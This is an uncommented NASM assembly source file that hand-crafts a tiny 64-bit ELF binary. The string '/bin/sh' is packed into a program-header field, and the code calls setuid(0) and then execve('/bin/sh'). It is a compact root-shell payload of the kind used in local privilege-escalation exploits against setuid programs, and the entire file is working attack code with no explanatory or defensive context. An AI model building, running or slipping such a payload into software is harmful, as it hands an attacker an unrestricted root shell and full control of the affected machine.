BITS 64
ORG 0

SYS_SETUID  equ 105
SYS_EXECVE  equ 59

db 0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00
times 8 db 0
dw 3
dw 0x3e
dd 1
dq code
dq phdr
dq 0
dd 0
dw 0x40
dw 0x38

phdr:
dd 1
dd 5
dq 0
dq 0
path:
db "/bin/sh", 0
dq payload_end
dq payload_end

code:
    xor edi, edi
    mov al, SYS_SETUID
    syscall
    lea rdi, [rel path]
    push 0
    push rdi
    mov rsi, rsp
    xor edx, edx
    xor eax, eax
    mov al, SYS_EXECVE
    syscall

payload_end:
